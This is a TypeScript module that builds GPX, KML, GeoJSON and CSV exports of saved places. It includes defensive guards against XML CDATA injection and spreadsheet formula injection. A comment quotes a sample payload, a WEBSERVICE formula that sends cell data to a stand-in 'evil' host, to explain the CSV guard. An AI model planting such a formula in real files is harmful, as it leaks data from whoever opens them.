// A place, or a set of them, as a GPX, KML, GeoJSON or CSV file's text. Both
// clients draw from this one builder so a file leaves Logjam Web and Logjam GPS
// byte for byte alike; only where it goes (a download, a chosen folder) is theirs.
import type { TPlace } from "./apiTypes.js";
import { formatCanyonGrade, isCanyonGradeKey } from "./canyonGrade.js";
import { escapeXml } from "./escapeXml.js";
import { userFieldValues } from "./fieldValues.js";
import { fieldValueLabel, SOURCES_FIELD_KEY } from "./placeTypes.js";
import {
  GEOJSON_MIME_TYPE,
  GPX_MIME_TYPE,
  KML_MIME_TYPE,
} from "./routeExport.js";
import type { TripLogCustomFieldDef } from "./tripLogFields.js";
import { t } from "./i18n.js";

/**
 * The CSV column naming a place's type, which Logjam Web's importer reads back
 * so a file lands in the type it came from. Under this one name only: a plain
 * "Type" is as likely to be a field of the user's own.
 */
export const PLACE_TYPE_HEADER = "placeType";

/** All the CSV needs of a place type: which place it names, and by what. */
export type PlaceTypeName = { id: string; name: string };

/** All a description needs of a definition: what to call the value. */
export type ExportFieldLabel = Pick<TripLogCustomFieldDef, "key" | "label">;

export type TExportFormat = "gpx" | "kml" | "geojson" | "csv";

/** The formats a place leaves in, in menu order, with the words for them. */
export const PLACE_EXPORT_FORMATS: { value: TExportFormat; label: string }[] = [
  { value: "gpx", label: t`GPX` },
  { value: "kml", label: t`KML` },
  { value: "geojson", label: t`GeoJSON` },
  { value: "csv", label: t`CSV` },
];

export type PlaceExportFile = {
  content: string;
  mimeType: string;
  filename: string;
};

// The user-meaningful place fields we are willing to put in an exported file.
// An explicit whitelist — NEVER spread the raw place record, which
// carries internal identifiers (ownerId, importBatchId, importKey, forkedFromId,
// ropeWikiSnapshot, _count, …) that must not leak into files users hand to third
// parties. The CSV columns are those of the import template, so a CSV export
// imports back. A GeoJSON export's points import back with their names, notes,
// sources and the attributes the chosen type has (vectorImport.ts; guard:
// placeExport.test.ts). GPX and KML carry the same as one description, which
// imports back as notes. `name`, `latitude`, `longitude` are handled separately.
const EXPORT_PROPERTY_KEYS = ["altNames", "notes"] as const;

// Grade keys leave through `placeFieldValues` with every other field the
// place's type carries — which is also what lets a campsite export its own
// fields instead of seven canyon columns full of nulls.
//
// `foreignFields` is DELIBERATELY NOT EXPORTED, and this is the one place to
// say why: it holds another user's field labels and values, carried in on a
// copy. Exporting it would put a third party's authored text into a file this
// user hands to a fourth. Same handling `ropeWikiSnapshot` already gets.
function placeSources(c: TPlace): [string, string][] {
  const sources = (c.fieldValues ?? {})[SOURCES_FIELD_KEY];
  return Array.isArray(sources) ? (sources as [string, string][]) : [];
}

// Every value the user can see on the place, WITHOUT the internal `_`-prefixed
// entries (`_sources` leaves separately, in its self-describing form).
function placeFieldValues(c: TPlace): Record<string, unknown> {
  return userFieldValues(c.fieldValues);
}

// Build the whitelisted property object for a GeoJSON feature. Explicit
// assignment per key (no spread) so a future field added to TPlace can't
// silently start leaking through the export. `sources` and `customFields` are
// the two allowed slices of `attributes` — see placeSources/placeCustomFields.
function exportProperties(c: TPlace): Record<string, unknown> {
  return {
    name: c.name,
    altNames: c.altNames,
    notes: c.notes,
    // Self-describing {label, url} objects (friendlier to third parties than
    // the internal positional [label, url] tuples).
    sources: placeSources(c).map(([label, url]) => ({ label, url })),
    // Every field the place's type carries, keyed by definition key. Still one
    // explicit assignment rather than a spread of the record: a future column
    // on TPlace cannot start leaking through here.
    fields: placeFieldValues(c),
    points: (c.points ?? []).map(({ name, latitude, longitude, note }) => ({
      name,
      latitude,
      longitude,
      ...(note && { note }),
    })),
  };
}

// A `]]>` inside CDATA content ends the section early — the remainder is then
// parsed as XML markup, so unescaped user text (notes, altNames, sources; a
// place shared with the exporter carries the OWNER's text) can inject
// arbitrary elements into the exported KML. Split the terminator
// across two adjacent CDATA sections, which XML concatenates back into the
// literal text: the standard escape for "]]>" inside CDATA.
function escapeCdata(s: string): string {
  return s.replace(/\]\]>/g, "]]]]><![CDATA[>");
}

/** A field's user-facing label, or its key when no definition describes it —
 *  which is the honest fallback for a value stored under a definition that has
 *  since been deleted, or one that arrived on a copy. */
function fieldLabel(key: string, defs: ExportFieldLabel[]): string {
  return defs.find((def) => def.key === key)?.label ?? key;
}

function descriptionText(c: TPlace, defs: ExportFieldLabel[]): string {
  const parts: string[] = [];
  if (c.altNames.length > 0)
    parts.push(t`Also known as: ${c.altNames.join(", ")}`);
  const grade = formatCanyonGrade(placeFieldValues(c));
  if (grade) parts.push(t`Canyon grade: ${grade}`);
  // Whatever the place's type carries, in the order the values are stored. The
  // labels a UI would show live on the definitions, which this module does not
  // have; the KEY is what a third-party reader gets, which is the same thing
  // the GeoJSON/CSV forms give them.
  for (const [key, value] of Object.entries(placeFieldValues(c))) {
    if (value === null || value === undefined || value === "") continue;
    if (isCanyonGradeKey(key)) continue;
    parts.push(`${fieldLabel(key, defs)}: ${String(value)}`);
  }
  if (c.notes) parts.push(t`Notes: ${c.notes}`);
  const sources = placeSources(c);
  if (sources.length > 0) {
    const list = sources
      .map(([label, url]) => (url ? `${label} (${url})` : label))
      .join(", ");
    parts.push(t`Sources: ${list}`);
  }
  return parts.join("\n");
}

function filenameSlug(name: string): string {
  return name
    .toLowerCase()
    .replace(/[^a-z0-9]+/g, "-")
    .replace(/^-|-$/g, "");
}

function dateStamp(): string {
  return new Date().toISOString().slice(0, 10).replace(/-/g, "");
}

function buildFilename(places: TPlace[], ext: TExportFormat): string {
  if (places.length === 1) {
    return `logjam-${filenameSlug(places[0].name)}.${ext}`;
  }
  return `logjam-places-${dateStamp()}.${ext}`;
}

function placesToGpx(places: TPlace[], defs: ExportFieldLabel[]): string {
  // A place's points follow it as waypoints of their own.
  const pointWpts = (c: TPlace) =>
    (c.points ?? []).map((p) =>
      [
        `  <wpt lat="${p.latitude}" lon="${p.longitude}">`,
        `    <name>${escapeXml(p.name)}</name>`,
        p.note ? `    <desc>${escapeXml(p.note)}</desc>` : "",
        `  </wpt>`,
      ]
        .filter(Boolean)
        .join("\n"),
    );
  const wpts = places
    .flatMap((c) => {
      const desc = descriptionText(c, defs);
      const own = [
        `  <wpt lat="${c.latitude}" lon="${c.longitude}">`,
        `    <name>${escapeXml(c.name)}</name>`,
        desc ? `    <desc>${escapeXml(desc)}</desc>` : "",
        `    <time>${c.updatedAt}</time>`,
        `  </wpt>`,
      ]
        .filter(Boolean)
        .join("\n");
      return [own, ...pointWpts(c)];
    })
    .join("\n");

  const xml = [
    `<?xml version="1.0" encoding="UTF-8"?>`,
    `<gpx version="1.1" creator="Logjam" xmlns="http://www.topografix.com/GPX/1/1">`,
    wpts,
    `</gpx>`,
  ].join("\n");

  return xml;
}

function placesToKml(places: TPlace[], defs: ExportFieldLabel[]): string {
  const pointMarks = (c: TPlace) =>
    (c.points ?? []).map((p) =>
      [
        `  <Placemark>`,
        `    <name>${escapeXml(p.name)}</name>`,
        p.note
          ? `    <description><![CDATA[${escapeCdata(p.note)}]]></description>`
          : "",
        `    <Point><coordinates>${p.longitude},${p.latitude},0</coordinates></Point>`,
        `  </Placemark>`,
      ]
        .filter(Boolean)
        .join("\n"),
    );
  const placemarks = places
    .flatMap((c) => {
      const desc = descriptionText(c, defs);
      const own = [
        `  <Placemark>`,
        `    <name>${escapeXml(c.name)}</name>`,
        desc
          ? `    <description><![CDATA[${escapeCdata(desc)}]]></description>`
          : "",
        `    <Point><coordinates>${c.longitude},${c.latitude},0</coordinates></Point>`,
        `  </Placemark>`,
      ]
        .filter(Boolean)
        .join("\n");
      return [own, ...pointMarks(c)];
    })
    .join("\n");

  const xml = [
    `<?xml version="1.0" encoding="UTF-8"?>`,
    `<kml xmlns="http://www.opengis.net/kml/2.2">`,
    `<Document>`,
    placemarks,
    `</Document>`,
    `</kml>`,
  ].join("\n");

  return xml;
}

function placesToGeoJson(places: TPlace[]): string {
  const features = places.map((c) => ({
    type: "Feature",
    geometry: { type: "Point", coordinates: [c.longitude, c.latitude] },
    // Whitelisted properties only — see exportProperties / EXPORT_PROPERTY_KEYS.
    properties: exportProperties(c),
  }));

  const collection = { type: "FeatureCollection", features };
  return JSON.stringify(collection, null, 2);
}

// Fixed CSV columns, in the order the import template lays them out
// (csvImport/placeTemplate.ts, which generates one per type) so an export can
// be re-imported unchanged, followed by `sources`. altNames serialise
// semicolon-separated, matching the template's "Alt Name 1; Alt Name 2"
// convention and parseAltNames on import. Custom-field (`attr:<key>`) columns
// are appended dynamically per exported set — see placesToCsv.
const CSV_COLUMNS = [
  "name",
  "latitude",
  "longitude",
  ...EXPORT_PROPERTY_KEYS,
  "sources",
  PLACE_TYPE_HEADER,
] as const;

// Excel/LibreOffice/Sheets treat a cell starting with =, +, -, @ (or a tab/CR
// that a formula scanner skips past) as a formula to evaluate on open — CSV
// injection. A place name/notes/custom-field value like
// `=WEBSERVICE("https://evil/?d="&A1)` survives CSV quoting
// unmodified and executes for whoever opens the file (the
// cross-user path is real — a sharee can export the owner's notes). Prefix a
// `'` so spreadsheet apps render it as inert text; csvField still quotes
// the cell as needed around that prefix.
//
// Only applied to free-text columns (below), NOT to latitude/longitude/the
// numeric grade columns: those are always `String(number)` — a negative
// coordinate ("-33.5") is a valid numeric literal spreadsheet software parses
// as a number rather than evaluating as a formula, and prefixing it would
// corrupt Logjam Web's own CSV round-trip (parseLatLng on re-import).
function neutralizeFormula(value: string): string {
  return /^[=+\-@\t\r]/.test(value) ? `'${value}` : value;
}

// Columns whose cells can carry arbitrary user-authored text (as opposed to
// Logjam Web's own numeric formatting) — the formula-injection guard applies
// only to these.
const CSV_TEXT_COLUMNS = new Set<(typeof CSV_COLUMNS)[number]>([
  "name",
  "altNames",
  "notes",
  "sources",
  // A custom type's name is user text.
  PLACE_TYPE_HEADER,
]);

function csvCell(
  c: TPlace,
  column: (typeof CSV_COLUMNS)[number],
  typeName: string,
): string {
  switch (column) {
    case "name":
      return c.name;
    case "latitude":
      return String(c.latitude);
    case "longitude":
      return String(c.longitude);
    case PLACE_TYPE_HEADER:
      return typeName;
    case "altNames":
      return c.altNames.join("; ");
    case "notes":
      return c.notes ?? "";
    case "sources": {
      // Serialised as the JSON [[label, url], …] form that parseSources
      // round-trips losslessly (a "; " token join can't preserve a
      // user-authored label on a URL source). Empty cell when there are none.
      const sources = placeSources(c);
      return sources.length > 0 ? JSON.stringify(sources) : "";
    }
    default: {
      // The remaining columns are nullable numbers; empty string for null so the
      // cell round-trips to "no value" rather than the literal "null".
      const value = c[column];
      return value == null ? "" : String(value);
    }
  }
}

// Every FIELD key present across the exported set, sorted for a stable column
// order. Each becomes an `attr:<key>` column the CSV importer auto-maps
// straight back to the matching field role (see detectPlaceColumns).
//
// The seven grade keys arrive through here rather than as fixed columns,
// which is what makes an export of campsites carry `capacity` and no grades,
// and an export of canyons carry the grades and no `capacity`.
function collectFieldKeys(places: TPlace[]): string[] {
  const keys = new Set<string>();
  for (const c of places) {
    for (const key of Object.keys(placeFieldValues(c))) keys.add(key);
  }
  return [...keys].sort();
}

// RFC 4180 quoting, the same cells Papa.unparse quotes: a cell holding a quote,
// comma or line break, or padded with a space. Rows end CRLF.
function csvField(value: string): string {
  return /[",\r\n]|^ | $/.test(value)
    ? `"${value.replace(/"/g, '""')}"`
    : value;
}

function placesToCsv(places: TPlace[], types: PlaceTypeName[]): string {
  const attrKeys = collectFieldKeys(places);
  const header = [...CSV_COLUMNS, ...attrKeys.map((key) => `attr:${key}`)];
  const rows = places.map((c) => {
    const fieldValues = placeFieldValues(c);
    const cells: string[] = CSV_COLUMNS.map((column) => {
      const cell = csvCell(
        c,
        column,
        types.find((t) => t.id === c.placeTypeId)?.name ?? "",
      );
      return CSV_TEXT_COLUMNS.has(column) ? neutralizeFormula(cell) : cell;
    });
    for (const key of attrKeys) {
      // Empty cell for places lacking the field; String() for present values
      // (custom-field values re-ingest as strings via the `attr:<key>` role),
      // except a built-in field that gives its values words, which leaves as
      // its word ("C2") and is read back from it or from its number.
      // Custom-field values are free-form user text — formula-injection guard
      // applies here too.
      const value = fieldValues[key];
      cells.push(
        value == null
          ? ""
          : neutralizeFormula(fieldValueLabel(key, value) ?? String(value)),
      );
    }
    return cells;
  });
  return [header, ...rows].map((r) => r.map(csvField).join(",")).join("\r\n");
}

/**
 * `defs` label the field values in the human-readable GPX/KML descriptions.
 * They are optional because the machine-readable forms do not need them — CSV
 * and GeoJSON key by `key` so the file round-trips back through import, and a
 * label is not stable enough to key on (a rename would break the round trip).
 * Absent, a description falls back to the key, which is what a value whose
 * definition has been deleted gets anyway. `types` name each place's type in
 * the CSV; a place whose type is not among them gets an empty cell.
 */
export function buildPlaceExport(
  places: TPlace[],
  format: TExportFormat,
  defs: ExportFieldLabel[] = [],
  types: PlaceTypeName[] = [],
): PlaceExportFile {
  const filename = buildFilename(places, format);
  switch (format) {
    case "gpx":
      return {
        content: placesToGpx(places, defs),
        mimeType: GPX_MIME_TYPE,
        filename,
      };
    case "kml":
      return {
        content: placesToKml(places, defs),
        mimeType: KML_MIME_TYPE,
        filename,
      };
    case "geojson":
      return {
        content: placesToGeoJson(places),
        mimeType: GEOJSON_MIME_TYPE,
        filename,
      };
    case "csv":
      return {
        content: placesToCsv(places, types),
        mimeType: "text/csv",
        filename,
      };
  }
}
